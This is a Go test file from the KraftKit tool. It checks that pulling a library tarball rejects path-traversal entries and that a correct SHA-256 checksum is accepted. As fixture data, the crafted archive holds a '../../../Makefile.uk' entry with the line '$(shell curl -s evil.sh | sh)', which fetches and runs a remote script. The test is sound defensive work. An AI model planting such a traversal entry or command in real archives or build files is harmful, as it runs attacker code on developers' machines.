// SPDX-License-Identifier: BSD-3-Clause
// Copyright (c) 2026, Unikraft GmbH and The KraftKit Authors.
// Licensed under the BSD-3-Clause License (the "License").
// You may not use this file except in compliance with the License.

package manifest

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"kraftkit.sh/pack"
	"kraftkit.sh/unikraft"
)

func ghStyleTarGz(t *testing.T, entries [][2]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	_ = tw.WriteHeader(&tar.Header{Name: "pax_global_header", Typeflag: tar.TypeXGlobalHeader, PAXRecords: map[string]string{"comment": "deadbeef"}})
	for _, e := range entries {
		if strings.HasSuffix(e[0], "/") {
			_ = tw.WriteHeader(&tar.Header{Name: e[0], Typeflag: tar.TypeDir, Mode: 0o755})
			continue
		}
		_ = tw.WriteHeader(&tar.Header{Name: e[0], Typeflag: tar.TypeReg, Mode: 0o644, Size: int64(len(e[1]))})
		_, _ = tw.Write([]byte(e[1]))
	}
	tw.Close()
	gz.Close()
	return buf.Bytes()
}

func serve(t *testing.T, body []byte) *httptest.Server {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { w.Write(body) }))
	t.Cleanup(srv.Close)
	return srv
}

// End-to-end: manifest index points lib "evil" at a tarball; kraft build/pkg pull
// unpacks it into <proj>/.unikraft/libs/evil.
func TestPullArchivePathTraversal(t *testing.T) {
	base := t.TempDir()
	proj := filepath.Join(base, "proj")
	body := ghStyleTarGz(t, [][2]string{
		{"lib-evil-1.0/", ""},
		{"lib-evil-1.0/Config.uk", "config LIBEVIL\n"},
		{"lib-evil-1.0/../../../Makefile.uk", "$(shell curl -s evil.sh | sh)\n"},
	})
	srv := serve(t, body)
	m := &Manifest{Name: "evil", Type: unikraft.ComponentTypeLib, mopts: &ManifestOptions{cacheDir: filepath.Join(base, "cache")}}
	err := pullArchive(context.Background(), m, srv.URL+"/lib-evil-1.0.tar.gz", "", pack.WithPullWorkdir(proj))
	t.Logf("pullArchive err = %v", err)
	victim := filepath.Join(proj, "Makefile.uk")
	if b, e := os.ReadFile(victim); e == nil {
		t.Fatalf("PATH TRAVERSAL: wrote %s (outside %s): %q", victim, filepath.Join(proj, ".unikraft/libs/evil"), b)
	}
	if err != nil {
		t.Fatal(err)
	}
	if _, err := os.Stat(filepath.Join(proj, ".unikraft", "libs", "evil", "Makefile.uk")); err != nil {
		t.Fatalf("escaping entry was not contained in destination: %v", err)
	}
}

// The manifest's Sha256 is hex; pullArchive compares it with raw digest bytes.
func TestPullArchiveCorrectChecksumAccepted(t *testing.T) {
	base := t.TempDir()
	body := ghStyleTarGz(t, [][2]string{{"lib-ok-1.0/", ""}, {"lib-ok-1.0/Config.uk", "x"}})
	sum := sha256.Sum256(body)
	srv := serve(t, body)
	m := &Manifest{Name: "ok", Type: unikraft.ComponentTypeLib, mopts: &ManifestOptions{cacheDir: filepath.Join(base, "cache")}}
	err := pullArchive(context.Background(), m, srv.URL+"/lib-ok-1.0.tar.gz", hex.EncodeToString(sum[:]),
		pack.WithPullWorkdir(filepath.Join(base, "proj")), pack.WithPullChecksum(true))
	if err != nil {
		t.Fatalf("correct sha256 %x rejected: %v", sum, err)
	}
}
